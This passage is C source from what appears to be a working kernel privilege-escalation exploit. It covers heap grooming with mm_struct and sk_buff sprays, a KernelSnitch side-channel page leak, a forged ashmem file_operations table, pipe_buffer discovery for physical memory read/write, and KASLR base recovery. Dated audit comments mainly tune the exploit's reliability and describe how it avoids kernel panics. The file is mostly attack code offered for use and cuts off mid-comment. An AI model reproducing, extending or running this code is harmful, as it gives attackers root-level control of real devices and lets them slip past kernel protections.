#include "common.h"

/* PIPE_SHAPE_ROUNDS removed: was 0, shape code never executed */
#define PHYSRW_PROOF_OFF 0x7000
#define PHYS_READ_TAG "nebusec_70687973727730"
#define PHYS_WRITE_TAG "nebusec_70687973727731"
#define PHYS64_SEED 0x306365737562656eULL
#define PHYS64_NEXT 0x316365737562656eULL

static int pipe_objects_ready;
/* pipe_fds_n/c/e removed: only used by deleted shape_pipe_cache functions */
static int pipe_fds_drain[PIPE_DRAIN][2];
static int pipe_fds_reclaim[PIPE_RECLAIM][2];

/*
 * AUDIT P-5 (round 4, 2026-12-12): the pipe-page preparation runs in a FORKED
 * CHILD (prepare_pipe_buffer_page -> fork -> prepare_pipe_buffer_page_child).
 * SYSCHK() expands to pr_error() -> exit(-1), which in a forked child runs the
 * parent's atexit handlers and, more importantly, is the wrong tool here:
 *
 *   - a child failure is NOT fatal to the exploit; the parent detects it via a
 *     short read and must return -1 so try_cfi_stage() can restore the real
 *     *ashmem_misc.fops (which is still the fake table at this point), and
 *   - premise SYSCHK relies on ("we are the only process, dying is clean") is
 *     false after fork.
 *
 * These helpers log to stderr (still shared) and _exit() the CHILD immediately,
 * skipping atexit and flushing nothing that matters. The parent's contract is
 * unchanged: short read -> (uintptr_t)-1.
 */
#define CHK_EXIT(expr)                                                       \
  do {                                                                       \
    if ((expr) == -1) {                                                      \
      pr_warning("pipe child: %s failed errno=%d\n", #expr, errno);           \
      _exit(11);                                                             \
    }                                                                        \
  } while (0)

#define CHK_EXIT_FD(expr, fd_)                                               \
  do {                                                                       \
    if ((expr) == -1) {                                                      \
      pr_warning("pipe child: %s failed errno=%d\n", #expr, errno);           \
      close(fd_);                                                            \
      _exit(12);                                                             \
    }                                                                        \
  } while (0)

/*
 * AUDIT P-5 (round 4) — pin_to_core() in kernelsnitch/utils.h is a
 * `static inline` that SYSCHK()s sched_setaffinity, so it inlines a
 * printf+exit(-1) into every caller, including the pipe child. util.c's
 * pin_to_core_soft() is the non-fatal variant; use it directly.
 */
#define pipe_child_pin_to_core(core) pin_to_core_soft(core)

pid_t pipe_prepare_child = -1;
uint64_t kmalloc_pipe_cache;
uint64_t kmalloc_normal_1k_cache;
uint64_t kmalloc_normal_2k_cache;
uint64_t kmalloc_cgroup_1k_cache;
uint64_t kmalloc_cgroup_2k_cache;
uint64_t candidate_slab_cache;
int pipe_cache_gate_ok;
uintptr_t pipebuf_page_base;
uintptr_t pipebuf_addr;
int pipebuf_pipe_idx = -1;
char physrw_readback[64];
char physrw_after_write[64];
int physrw_read_ok;
int physrw_write_ok;
int pipe_scan_vmemmap;
int pipe_scan_ops;
int pipe_scan_len;
uint64_t pipe_scan_first_ops;
uint64_t physrw_read64_before;
uint64_t physrw_read64_after;
uint64_t physrw_write64_value;
int physrw_read64_ok;
int physrw_write64_ok;

/*
 * AUDIT P-5 (round 4, 2026-12-12): was `void init_ctx()` with
 * pr_error() -> exit(-1) on calloc failure, followed by an unreachable
 * _exit(1). Both are wrong for this function's two lives:
 *   - in the pipe CHILD it is called 4x per groom; an OOM must not kill the
 *     process while the parent holds a fake *ashmem_misc.fops, and
 *   - the following _exit(1) was dead code because pr_error never returns.
 * Return 0 on success / -1 on failure and let callers report it.
 */
int init_ctx(struct mm_ctx *ctx, size_t cnt) {
  ctx->mm_cnt = cnt;
  ctx->childs = calloc(sizeof(pid_t), cnt);
  ctx->memfds = calloc(sizeof(int), cnt);
  if (!ctx->childs || !ctx->memfds) {
    pr_warning("init_ctx: calloc OOM cnt=%zu — reporting failure to caller\n",
               cnt);
    fsync(STDERR_FILENO);
    free(ctx->childs);
    free(ctx->memfds);
    ctx->childs = NULL;
    ctx->memfds = NULL;
    ctx->mm_cnt = 0;
    return -1;
  }
  return 0;
}

void resize_pipe_slots(int pipefd[2], size_t slots) {
  /* Non-fatal: shell often hits EPERM on large F_SETPIPE_SZ; keep default size. */
  if (fcntl(pipefd[0], F_SETPIPE_SZ, slots * PAGE_SIZE) < 0) {
    pr_info("resize_pipe_slots slots=%zu errno=%d (continue)\n", slots, errno);
  }
}

/*
 * AUDIT P-9 (round 6, 2026-12-12): was
 *
 *     SYSCHK(pipe(pipefd));            // = pr_error() -> exit(-1)
 *     resize_pipe_slots(pipefd, 2);
 *
 * This is called by prepare_pipe_buffer_page(), i.e. with *ashmem_misc.fops
 * already pointing at the sprayed page (install_pipe_physrw <- try_cfi_stage).
 * EMFILE/ENFILE is a plausible condition here: PIPE_DRAIN + PIPE_RECLAIM (480)
 * pipes take 960 fds on top of the memfds the groom keeps open, so exiting on a
 * failed pipe() skipped try_cfi_stage()'s `fail:` restore and left a dangling
 * file_operations table.
 *
 * Return 0 on success / -1 on failure (the caller cleans up and returns
 * (uintptr_t)-1, which its callers honour). Both slots are set to -1 first so a
 * later close pass can never touch a stale or uninitialised descriptor.
 */
int make_pipe_object(int pipefd[2]) {
  pipefd[0] = -1;
  pipefd[1] = -1;
  /* AUDIT R42: pipe2(O_CLOEXEC) prevents leaking pipe fds into exec'd daemons. */
  if (pipe2(pipefd, O_CLOEXEC) != 0) {
    pr_warning("make_pipe_object: pipe() failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    pipefd[0] = -1;
    pipefd[1] = -1;
    return -1;
  }
  resize_pipe_slots(pipefd, 2);
  return 0;
}

void alloc_pipe_object(int pipefd[2]) {
  resize_pipe_slots(pipefd, PIPE_BUFFER_SLOTS);
}

/* shape_pipe_cache_once / shape_pipe_cache removed: dead code (rounds=0) */

uintptr_t prepare_pipe_buffer_page_child(void) {
  /* AUDIT R42: zero-init all ctxs and track resources for child_fail cleanup. */
  struct mm_ctx prep = {0}, spray = {0}, pre = {0}, post = {0};
  size_t objs_per_slab = ORDER3_SIZE / MM_STRUCT_SZ;
  pid_t leak_child = -1;
  int leak_memfd = -1;
  int leak_reaped = 0;
  unsigned char *buf = NULL;
  int skb_sv[2] = {-1, -1};
  int pcp_sv[2] = {-1, -1};

  if (init_ctx(&prep, 32 * objs_per_slab) != 0 ||
      init_ctx(&spray, (1 + MM_PARTIALS) * objs_per_slab) != 0 ||
      init_ctx(&pre, objs_per_slab - 1) != 0 ||
      init_ctx(&post, objs_per_slab) != 0) {
    pr_warning("pipe child: mm_ctx allocation failed — aborting groom\n");
    fsync(STDERR_FILENO);
    goto child_fail;
  }

  for (size_t i = 0; i < prep.mm_cnt; i++) {
    prep.childs[i] = -1;
    prep.memfds[i] = clone_memfd();
    if (prep.memfds[i] < 0) { // AUDIT R42: abort groom on clone_memfd failure
      pr_warning("pipe child: prep clone_memfd failed at %zu errno=%d\n", i,
                 errno);
      goto child_fail;
    }
  }
  for (size_t i = 0; i < spray.mm_cnt; i++) {
    spray.childs[i] = -1;
    spray.memfds[i] = clone_memfd();
    if (spray.memfds[i] < 0) { // AUDIT R42
      pr_warning("pipe child: spray clone_memfd failed at %zu errno=%d\n", i,
                 errno);
      goto child_fail;
    }
  }

  setup_kernelsnitch();

  for (size_t i = 0; i < pre.mm_cnt; i++) {
    pre.childs[i] = -1;
    pre.memfds[i] = clone_memfd();
    if (pre.memfds[i] < 0) { // AUDIT R42
      pr_warning("pipe child: pre clone_memfd failed at %zu errno=%d\n", i,
                 errno);
      goto child_fail;
    }
  }
  leak_child = clone_leak_child();
  if (leak_child < 0) {
    pr_warning("pipe child: clone_leak_child failed errno=%d\n", errno);
    fsync(STDERR_FILENO);
    goto child_fail;
  }
  for (size_t i = 0; i < post.mm_cnt; i++) {
    post.childs[i] = -1;
    post.memfds[i] = clone_memfd();
    if (post.memfds[i] < 0) { // AUDIT R42
      pr_warning("pipe child: post clone_memfd failed at %zu errno=%d\n", i,
                 errno);
      goto child_fail;
    }
  }
  leak_memfd = open_memfd(leak_child);
  if (leak_memfd < 0) {
    pr_warning("pipe child: open_memfd(leak_child=%d) failed errno=%d\n",
               (int)leak_child, errno);
    fsync(STDERR_FILENO);
    goto child_fail;
  }

  for (size_t i = 0; i < pre.mm_cnt; i++) {
    kill_child(pre.childs[i]);
  }
  for (size_t i = 0; i < post.mm_cnt; i++) {
    kill_child(post.childs[i]);
  }
  for (size_t i = 0; i < spray.mm_cnt; i++) {
    kill_child(spray.childs[i]);
  }
  /* round 34 (CORE-F2): EINTR-safe waitpid. AUDIT R42: report failure via
   * child_fail so the outer fork block reports to the parent and _exits. */
  pid_t wr;
  do {
    wr = waitpid(leak_child, NULL, 0);
  } while (wr < 0 && errno == EINTR);
  if (wr >= 0) {
    leak_reaped = 1;
  } else {
    pr_warning("pipe child: waitpid(leak_child) failed errno=%d\n", errno);
    goto child_fail;
  }

  if (!kernelsnitch_collisions_ready()) {
    pr_warning("pipe child: KernelSnitch collision finding failed\n");
    fsync(STDERR_FILENO);
    goto child_fail;
  }

  // AUDIT R42: check malloc before memset.
  buf = malloc(SKB_SEND_SIZE);
  if (!buf) {
    pr_warning("pipe child: malloc(SKB_SEND_SIZE) failed — aborting\n");
    fsync(STDERR_FILENO);
    goto child_fail;
  }
  memset(buf, 0x50, SKB_SEND_SIZE);

  if (socketpair(AF_UNIX, SOCK_STREAM, 0, skb_sv) < 0 ||
      socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_sv) < 0) {
    pr_warning("pipe child: socketpair failed errno=%d\n", errno);
    goto child_fail;
  }

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = buf;
  iov.iov_len = SKB_SEND_SIZE;

  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  if (sendmsg(pcp_sv[0], &msg, 0) < 0) {
    pr_warning("pipe child: initial sendmsg failed errno=%d\n", errno);
    goto child_fail;
  }
  pipe_child_pin_to_core(CORE);

  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  // AUDIT R42: guard close() with fd >= 0 so we never call CHK_EXIT(close(-1)).
  for (size_t i = 0; i < pre.mm_cnt; i++) {
    if (pre.memfds[i] >= 0) {
      close(pre.memfds[i]);
      pre.memfds[i] = -1;
    }
  }
  for (size_t i = 0; i < post.mm_cnt - 1; i++) {
    if (post.memfds[i] >= 0) {
      close(post.memfds[i]);
      post.memfds[i] = -1;
    }
  }
  for (size_t i = 0; i < spray.mm_cnt; i += objs_per_slab) {
    if (spray.memfds[i] >= 0) {
      close(spray.memfds[i]);
      spray.memfds[i] = -1;
    }
  }
  if (pcp_sv[0] >= 0) {
    close(pcp_sv[0]);
    pcp_sv[0] = -1;
  }
  if (pcp_sv[1] >= 0) {
    close(pcp_sv[1]);
    pcp_sv[1] = -1;
  }

  sched_yield();
  sched_yield();
  sched_yield();
  sched_yield();
  if (leak_memfd >= 0) {
    close(leak_memfd);
    leak_memfd = -1;
  }
  if (sendmsg(skb_sv[0], &msg, 0) < 0) {
    pr_warning("pipe child: skb reclaim sendmsg failed errno=%d\n", errno);
    goto child_fail;
  }

  run_kernelsnitch_bruteforce();
  uintptr_t leaked = cleanup_kernelsnitch();
  if (leaked == (uintptr_t)-1) {
    pr_warning("pipe child: KernelSnitch sk_buff page leak failed\n");
    fsync(STDERR_FILENO);
    goto child_fail;
  }
  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);

  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    alloc_pipe_object(pipe_fds_drain[i]);
  }

  pipe_child_pin_to_core(CORE);
  if (skb_sv[0] >= 0) {
    close(skb_sv[0]);
    skb_sv[0] = -1;
  }
  if (skb_sv[1] >= 0) {
    close(skb_sv[1]);
    skb_sv[1] = -1;
  }
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    alloc_pipe_object(pipe_fds_reclaim[i]);
  }

  free(buf);
  return base;

child_fail:
  /* AUDIT R42: release all child-owned memfds/sockets/buffers and return -1;
   * the fork parent writes the failure and _exit()s immediately (no sleep). */
  for (int k = 0; k < 2; k++) {
    if (skb_sv[k] >= 0) {
      close(skb_sv[k]);
      skb_sv[k] = -1;
    }
    if (pcp_sv[k] >= 0) {
      close(pcp_sv[k]);
      pcp_sv[k] = -1;
    }
  }
  if (leak_memfd >= 0) {
    close(leak_memfd);
    leak_memfd = -1;
  }
  struct mm_ctx *ctxs[4] = {&prep, &spray, &pre, &post};
  for (int c = 0; c < 4; c++) {
    if (ctxs[c]->memfds) {
      for (size_t i = 0; i < ctxs[c]->mm_cnt; i++) {
        if (ctxs[c]->memfds[i] >= 0) {
          close(ctxs[c]->memfds[i]);
          ctxs[c]->memfds[i] = -1;
        }
      }
    }
    free_ctx_storage(ctxs[c]);
  }
  if (leak_child > 0 && !leak_reaped) {
    kill_child(leak_child);
  }
  free(buf);
  return (uintptr_t)-1;
}

/*
 * AUDIT P-9 (round 6, 2026-12-12): close every pipe object recorded in
 * pipe_fds_drain/pipe_fds_reclaim and mark the slots "not open" (-1).
 *
 * The -1 guard matters: the two arrays are static (zero-initialised), so a
 * close pass that ran before all slots were filled would otherwise close fd 0
 * (stdin). Guards also make a repeated close pass a harmless no-op instead of
 * an EBADF storm or, worse, a double close of a re-used descriptor.
 */
static void close_pipe_objects(void) {
  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    if (pipe_fds_drain[i][0] >= 0) {
      close(pipe_fds_drain[i][0]);
      pipe_fds_drain[i][0] = -1;
    }
    if (pipe_fds_drain[i][1] >= 0) {
      close(pipe_fds_drain[i][1]);
      pipe_fds_drain[i][1] = -1;
    }
  }
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    if (pipe_fds_reclaim[i][0] >= 0) {
      close(pipe_fds_reclaim[i][0]);
      pipe_fds_reclaim[i][0] = -1;
    }
    if (pipe_fds_reclaim[i][1] >= 0) {
      close(pipe_fds_reclaim[i][1]);
      pipe_fds_reclaim[i][1] = -1;
    }
  }
}

uintptr_t prepare_pipe_buffer_page(void) {
  /* PIPE_SHAPE_ROUNDS != 0 block removed: was always dead (rounds=0) */
  /*
   * AUDIT P-9 (round 6, 2026-12-12): every slot starts as -1 (see
   * close_pipe_objects()) and pipe_objects_ready is published BEFORE the
   * allocations, so whichever way this function leaves — including the
   * make_pipe_object() failure paths below — a later reset_pipe_attempt()
   * closes exactly the descriptors that were really opened and nothing else.
   *
   * Note this keeps the old behaviour on re-entry without a preceding
   * reset_pipe_attempt(): the bookkeeping is overwritten, exactly as the old
   * `pipe(pipefd)` overwrote it, so no NEW leak is introduced here. The retry
   * loop in fops.c always calls reset_pipe_attempt() first.
   */
  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    pipe_fds_drain[i][0] = -1;
    pipe_fds_drain[i][1] = -1;
  }
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    pipe_fds_reclaim[i][0] = -1;
    pipe_fds_reclaim[i][1] = -1;
  }
  pipe_objects_ready = 1;

  for (size_t i = 0; i < PIPE_DRAIN; i++) {
    if (make_pipe_object(pipe_fds_drain[i]) != 0) {
      /*
       * AUDIT P-9 (round 6): a failed pipe() here (EMFILE/ENFILE with 480
       * pipes + the memfds of the groom) used to SYSCHK() -> exit(-1) while
       * *ashmem_misc.fops was the fake table. Release what we opened and hand
       * the documented (uintptr_t)-1 back to the caller instead.
       */
      pr_warning("phys step: drain pipe %zu/%d create failed errno=%d — "
                 "releasing %d pipe(s) created so far and returning failure\n",
                 i, (int)PIPE_DRAIN, errno, (int)i);
      fsync(STDERR_FILENO);
      close_pipe_objects();
      return (uintptr_t)-1;
    }
  }
  for (size_t i = 0; i < PIPE_RECLAIM; i++) {
    if (make_pipe_object(pipe_fds_reclaim[i]) != 0) {
      pr_warning("phys step: reclaim pipe %zu/%d create failed errno=%d — "
                 "releasing the pipe objects and returning failure\n",
                 i, (int)PIPE_RECLAIM, errno);
      fsync(STDERR_FILENO);
      close_pipe_objects();
      return (uintptr_t)-1;
    }
  }

  /*
   * AUDIT P-4/P-5 (round 4, 2026-12-12): this function used SYSCHK() for
   * pipe()/fork()/close() and a bare pr_error() for the short read. Both exit
   * the process, and this function runs inside install_pipe_physrw() — i.e.
   * with *ashmem_misc.fops already pointing at the sprayed page. An exit here
   * skips try_cfi_stage()'s `fail:` restore and leaves a dangling
   * file_operations table.
   *
   * All three callers already treat (uintptr_t)-1 as "failed":
   *   pipe.c:820 (install_pipe_physrw)  -> returns 0 -> try_cfi fail:
   *   main.c:183 (run_main_route_threads worker) -> sets flag, page stays 0
   *   main.c:324 (KERNELSNITCH_ONLY diag) -> prints leak failed
   * so returning -1 is the correct contract; it just was never used.
   */
  int result_pipe[2] = {-1, -1};
  /* AUDIT R42: O_CLOEXEC pipe2 and unified cleanup on pipe/fork/read failures. */
  if (pipe2(result_pipe, O_CLOEXEC) != 0) {
    pr_warning("phys step: pipe2() failed errno=%d — cannot prepare pipe page\n",
               errno);
    fsync(STDERR_FILENO);
    close_pipe_objects();
    pipe_objects_ready = 0;
    return (uintptr_t)-1;
  }
  pid_t child = fork();
  if (child < 0) {
    pr_warning("phys step: fork() failed errno=%d — cannot prepare pipe page\n",
               errno);
    fsync(STDERR_FILENO);
    if (result_pipe[0] >= 0) close(result_pipe[0]);
    if (result_pipe[1] >= 0) close(result_pipe[1]);
    close_pipe_objects();
    pipe_objects_ready = 0;
    return (uintptr_t)-1;
  }
  if (child == 0) {
    /* This child never touches ashmem fops: it only prepares the pipe page,
     * reports its base, and sleeps. Disarm the inherited dirty guard so an
     * external timeout SIGTERM terminates it cleanly instead of parking it
     * here for the full 20-minute loop. The parent's guard stays armed. */
    disarm_kernel_dirty_guard();
    if (result_pipe[0] >= 0) close(result_pipe[0]);
    uintptr_t base = prepare_pipe_buffer_page_child();
    if (base == 0 || base == (uintptr_t)-1) {
      base = (uintptr_t)-1;
    }
    ssize_t wr = write(result_pipe[1], &base, sizeof(base));
    (void)wr;
    /* AUDIT R42: close result_pipe write end immediately after reporting. */
    close(result_pipe[1]);
    if (base == (uintptr_t)-1) {
      /* AUDIT R42: only a VALID base keeps the groom alive. On failure exit
       * immediately (already cleaned up inside the child helper). */
      _exit(1);
    }
    for (int i = 0; i < 20; i++) {
      sleep(60);
    }
    _exit(0);
  }

  pipe_prepare_child = child;
  close(result_pipe[1]);
  result_pipe[1] = -1;

  /* AUDIT R42: non-blocking read with 30s total budget; every 100ms check
   * whether the child exited without reporting (waitpid WNOHANG liveness). */
  int rfl = fcntl(result_pipe[0], F_GETFL);
  if (rfl >= 0) {
    fcntl(result_pipe[0], F_SETFL, rfl | O_NONBLOCK);
  }
  uintptr_t base = 0;
  size_t got = 0;
  int child_reaped = 0;
  struct timespec ts_start, ts_now;
  clock_gettime(CLOCK_MONOTONIC, &ts_start);
  int64_t deadline_ms = (int64_t)ts_start.tv_sec * 1000 + ts_start.tv_nsec / 1000000 + 30000;
  while (got < sizeof(base)) {
    clock_gettime(CLOCK_MONOTONIC, &ts_now);
    int64_t now_ms = (int64_t)ts_now.tv_sec * 1000 + ts_now.tv_nsec / 1000000;
    int64_t rem_ms = deadline_ms - now_ms;
    if (rem_ms <= 0) {
      pr_warning("phys step: pipe page base report TIMEOUT after 30s (got=%zu)\n", got);
      break;
    }
    int st = 0;
    pid_t wp = waitpid(pipe_prepare_child, &st, WNOHANG);
    if (wp == pipe_prepare_child || (wp < 0 && errno != EINTR)) {
      child_reaped = 1;
      pipe_prepare_child = -1;
    }
    struct pollfd rpfd = { .fd = result_pipe[0], .events = POLLIN, .revents = 0 };
    int ptimeout = rem_ms < 100 ? (int)rem_ms : 100;
    int pr = poll(&rpfd, 1, ptimeout);
    if (pr < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (pr > 0 && (rpfd.revents & (POLLIN | POLLHUP | POLLERR))) {
      ssize_t n = read(result_pipe[0], (char *)&base + got, sizeof(base) - got);
      if (n > 0) {
        got += (size_t)n;
        continue;
      }
      if (n == 0) {
        pr_warning("phys step: result_pipe EOF before full base (got=%zu)\n", got);
        break;
      }
      if (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR) {
        break;
      }
    }
    if (child_reaped && got < sizeof(base)) {
      /* Child exited and pipe drained of a full base — never block waiting. */
      ssize_t n = read(result_pipe[0], (char *)&base + got, sizeof(base) - got);
      if (n > 0) {
        got += (size_t)n;
        continue;
      }
      pr_warning("phys step: pipe page child exited without base (got=%zu)\n", got);
      break;
    }
  }
  close(result_pipe[0]);
  result_pipe[0] = -1;

  if (got != sizeof(base) || base == 0 || base == (uintptr_t)-1) {
    /* AUDIT R42: unified failure cleanup — close created pipe objects and
     * kill/bounded-reap pipe_prepare_child before returning failure. */
    pr_warning("phys step: pipe page prepare failed (got=%zu base=%016llx) — "
               "cleaning up and returning failure\n",
               got, (unsigned long long)base);
    fsync(STDERR_FILENO);
    if (pipe_prepare_child > 0) {
      kill(pipe_prepare_child, SIGKILL);
      for (int i = 0; i < 50; i++) {
        pid_t wp = waitpid(pipe_prepare_child, NULL, WNOHANG);
        if (wp == pipe_prepare_child || (wp < 0 && errno != EINTR)) {
          break;
        }
        usleep(100000);
      }
      pipe_prepare_child = -1;
    }
    close_pipe_objects();
    pipe_objects_ready = 0;
    return (uintptr_t)-1;
  }
  return base;
}

void reset_pipe_attempt(void) {
  if (pipe_prepare_child > 0) {
    kill(pipe_prepare_child, SIGKILL);
    /* round 32 (CROSS-F4): retry on EINTR — the crash guard has no
     * SA_RESTART, and a signal must not make us abandon the reap. */
    while (waitpid(pipe_prepare_child, NULL, 0) < 0 && errno == EINTR) {
      /* retry */
    }
    pipe_prepare_child = -1;
  }

  if (pipe_objects_ready) {
    /*
     * AUDIT P-9 (round 6, 2026-12-12): the arrays may be partially filled when
     * prepare_pipe_buffer_page() failed on a pipe() and returned -1 early.
     * close_pipe_objects() closes only the descriptors that were really opened
     * (slots are initialised to -1) and marks them closed, so this pass can
     * never close stdin or an uninitialised fd, and running it twice is safe.
     */
    close_pipe_objects();
    pipe_objects_ready = 0;
  }

  pipebuf_page_base = 0;
  pipebuf_addr = 0;
  pipebuf_pipe_idx = -1;
  pipe_cache_gate_ok = 0;
  candidate_slab_cache = 0;
  atomic_store(&pipe_prepare_request, 0);
  atomic_store(&pipe_prepare_done, 0);
}

uintptr_t direct_to_page(uintptr_t addr) {
  uintptr_t pfn = (addr - DIRECT_MAP_BASE) >> PAGE_SHIFT;
  return VMEMMAP_START + pfn * STRUCT_PAGE_SIZE;
}

uintptr_t direct_to_head_page(int fd, uintptr_t addr) {
  uintptr_t page = direct_to_page(addr);
  uintptr_t head_addr = page + STRUCT_PAGE_COMPOUND_HEAD_OFF;
  uint64_t compound_head = kernel_read64(fd, head_addr);
  if (compound_head & 1) {
    return compound_head & ~1ULL;
  }
  return page;
}

uintptr_t page_to_direct(uintptr_t page) {
  uintptr_t pfn = (page - VMEMMAP_START) / STRUCT_PAGE_SIZE;
  return DIRECT_MAP_BASE + (pfn << PAGE_SHIFT);
}

uintptr_t pipe_buf_ops_addr(void) {
  return text_addr(ANON_PIPE_BUF_OPS);
}

int pipe_cache_matches(uint64_t slab_cache) {
  if (slab_cache == 0) {
    return 0;
  }
  /*
   * Compound (order>0) pages: struct page +0x08 holds compound_head
   * (a vmemmap pointer), not slab_cache — the pipe_buffer objects on
   * such pages are still kmalloc-2k. Treat vmemmap-domain reads as
   * "compatible": find_pipe_buffer() is the real verification.
   */
  if ((slab_cache & 0xfffffffe00000000ULL) == 0xfffffffe00000000ULL) {
    return 1;
  }
  if (KMALLOC_PIPE_INDEX == 10) {
    return slab_cache == kmalloc_normal_1k_cache ||
           slab_cache == kmalloc_cgroup_1k_cache;
  }
  if (KMALLOC_PIPE_INDEX == 11) {
    return slab_cache == kmalloc_normal_2k_cache ||
           slab_cache == kmalloc_cgroup_2k_cache;
  }
  return slab_cache == kmalloc_pipe_cache;
}

int pipe_reclaim_cache_gate(int fd) {
  if (!is_direct_ptr(pipebuf_page_base)) {
    return 0;
  }

  uint64_t cache_slots[KMALLOC_CACHE_SLOTS];
  memset(cache_slots, 0, sizeof(cache_slots));
  uintptr_t kmalloc_caches = data_addr(KMALLOC_CACHES);
  kernel_read_data(fd, kmalloc_caches, cache_slots, sizeof(cache_slots));
  kmalloc_normal_1k_cache =
    cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_normal_2k_cache =
    cache_slots[KMALLOC_NORMAL_TYPE * KMALLOC_BUCKETS + 11];
  kmalloc_cgroup_1k_cache =
    cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 10];
  kmalloc_cgroup_2k_cache =
    cache_slots[KMALLOC_CGROUP_TYPE * KMALLOC_BUCKETS + 11];

  kmalloc_pipe_cache =
    kernel_read64(fd, data_addr(KMALLOC_CGROUP_PIPE_SLOT));
  for (size_t off = 0; off < ORDER3_SIZE; off += PAGE_SIZE) {
    uintptr_t page = pipebuf_page_base + off;
    uintptr_t head = direct_to_head_page(fd, page);
    uint64_t slab_cache = kernel_read64(fd, head + STRUCT_SLAB_CACHE_OFF);
    int cache_match = pipe_cache_matches(slab_cache);
    if (off == 0 || cache_match) {
      candidate_slab_cache = slab_cache;
    }
    if (cache_match) {
      pipebuf_page_base = page;
      pipe_cache_gate_ok = 1;
      return 1;
    }
  }

  pipe_cache_gate_ok = 0;
  return 0;
}

/*
 * a.so scans PIPE_SCAN_PAGES=30 chunks (0x7800 bytes) for pipe_buffer
 * objects, not just ORDER3_SIZE. pipebuf_page_base may be the page below
 * the actual pipe_buffer slab; scanning the wider window recovers it.
 * (a.so find_pipe_buffer: cmp x8, #0x1e with 0x400-byte chunks.)
 * NOTE: do NOT scan backward (base - N): base is the KernelSnitch leaked
 * page; pages below it may be unmapped and configfs read panics.
 * Chunk=0x100: configfs read of a slab page triggers HARDENED_USERCOPY
 * when the copy size exceeds the slab object size (run20 panic with
 * 0x400 chunks on a small-object page). 256B is safe for kmalloc-256+
 * objects and still fast enough.
 */
/*
 * AUDIT (2026-12-05): the scan window must not run past the ORDER-3 region
 * that was leaked/reclaimed. pipebuf_page_base may be re-based to the k-th
 * page of that region (pipe_reclaim_cache_gate), so a fixed 0x7800 window
 * from there can reach 0x6800 bytes past the end — into pages that may be
 * unmapped, and a configfs read of an unmapped page panics.
 */
#define PIPE_SCAN_BYTES (PIPE_SCAN_CHUNK * 30) /* 0x7800, matches a.so */
#define PIPE_SCAN_CHUNK_SAFE 0x100

static size_t pipe_scan_bytes_for(uintptr_t base) {
  size_t in_region = (size_t)(ORDER3_SIZE - (base & (ORDER3_SIZE - 1)));
  return PIPE_SCAN_BYTES < in_region ? PIPE_SCAN_BYTES : in_region;
}

int read_pipe_slab(int fd, uintptr_t base, unsigned char *slab) {
  size_t limit = pipe_scan_bytes_for(base);
  for (size_t off = 0; off < limit; off += PIPE_SCAN_CHUNK_SAFE) {
    size_t chunk = limit - off;
    if (chunk > PIPE_SCAN_CHUNK_SAFE) {
      chunk = PIPE_SCAN_CHUNK_SAFE;
    }
    if (kernel_read_data(fd, base + off, slab + off, chunk) !=
        (ssize_t)chunk) {
      return 0;
    }
  }
  return 1;
}

int find_pipe_buffer(int fd, uintptr_t base) {
  unsigned char slab[PIPE_SCAN_BYTES];
  pipebuf_addr = 0;
  pipebuf_pipe_idx = -1;
  pipe_scan_vmemmap = 0;
  pipe_scan_ops = 0;
  pipe_scan_len = 0;
  pipe_scan_first_ops = 0;
  if (!read_pipe_slab(fd, base, slab)) {
    return 0;
  }
  size_t scan_limit = pipe_scan_bytes_for(base);

  for (size_t off = 0;
       off + sizeof(struct user_pipe_buffer) <= scan_limit;
       off += 8) {
    struct user_pipe_buffer pb;
    memcpy(&pb, slab + off, sizeof(pb));
    if (pb.page >= VMEMMAP_START && pb.page < VMEMMAP_END) {
      pipe_scan_vmemmap++;
      if (pipe_scan_first_ops == 0) {
        pipe_scan_first_ops = pb.ops;
      }
    } else {
      continue;
    }
    if (pb.ops == pipe_buf_ops_addr()) {
      pipe_scan_ops++;
    }
    if (pb.len > 0 && pb.len <= PIPE_RECLAIM) {
      pipe_scan_len++;
    }
    if (pb.offset != 0 || pb.ops != pipe_buf_ops_addr() ||
        pb.flags != PIPE_BUF_FLAG_CAN_MERGE || pb.private != 0) {
      continue;
    }
    if (pb.len == 0 || pb.len > PIPE_RECLAIM) {
      continue;
    }

    pipebuf_addr = base + off;
    pipebuf_pipe_idx = (int)pb.len - 1;
    return 1;
  }

  /*
   * Side-channel bridge: if slab was readable but ops match failed because
   * kaslr_done=0 (unslid pipe_buf_ops_addr), recover KIMAGE from the first
   * real pipe_buffer.ops seen (KIMAGE-class pointer). Then caller may retry.
   * Requires arb-R already (read_pipe_slab); does not create arb-R by itself.
   */
  if (!kaslr_done && pipe_scan_first_ops &&
      ((pipe_scan_first_ops >> 48) == 0xffff) &&
      ((pipe_scan_first_ops & 0xfffffff000000000ULL) !=
       0xffffff8000000000ULL)) {
    uint64_t tb = pipe_scan_first_ops - (ANON_PIPE_BUF_OPS - KIMAGE_TEXT_BASE);
    if (apply_kimage_base(tb)) {
      pr_info("pipe KIMAGE from ops leak ops=%016llx base=%016zx slide=%016zx\n",
                 (unsigned long long)pipe_scan_first_ops, kaslr_base,
                 kaslr_slide);
    }
  }

  return 0;
}

/*
 * Timed blocking read: poll() first so a missed forge never hangs the
 * exploit forever (run46: read of slab task page blocked until the 115s
 * timeout killed us). Returns bytes read, or -2 on poll timeout, -1 on
 * poll/read error. A poll timeout means the forged pipe_buffer did NOT
 * land on this pipe's head — caller logs diagnostics and aborts cleanly.
 *
 * run81: poll() reported readable but the blocking read() still hung
 * forever (forged slot != head with stale len). Belt-and-suspenders:
 * a 2s SIGALRM interrupts the read (EINTR) so no pipe op can hang the
 * exploit — poll timeout alone was not enough.
 */
static void pipe_alarm_nop(int sig) {
  (void)sig;
}

/*
 * AUDIT (round 2, 2026-12-05): restore a forged pipe_buffer slot, retrying a
